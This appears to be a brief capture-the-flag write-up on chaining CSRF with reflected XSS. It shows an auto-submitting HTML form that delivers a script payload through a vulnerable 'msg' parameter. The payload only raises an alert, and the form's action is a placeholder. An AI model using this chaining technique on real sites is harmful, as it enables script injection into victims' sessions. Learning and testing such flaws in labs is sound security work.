


## Chain XSS with CSRF

## Patched 

as we can see we can not publish the flag no more using the admin cookies

## New Endpoint
![](pics/{95E43C58-DA94-4E78-86BD-D8A8628F467E}.png)
This is vulnerable to XSS

The endpoint accept a msg parameter that is rendered to the web page


## Exploit

Edit our index.html
```html

<form id='f' action"the ephemeral endpoint without the paramters" method="GET">
	<input type="hidden" name="msg" value="<script>alert('0xDEADBEEF');</script>">
</form>
<script>
	document.getElementById('f').submit();
</script>

```
This way we do not run into encoding issues

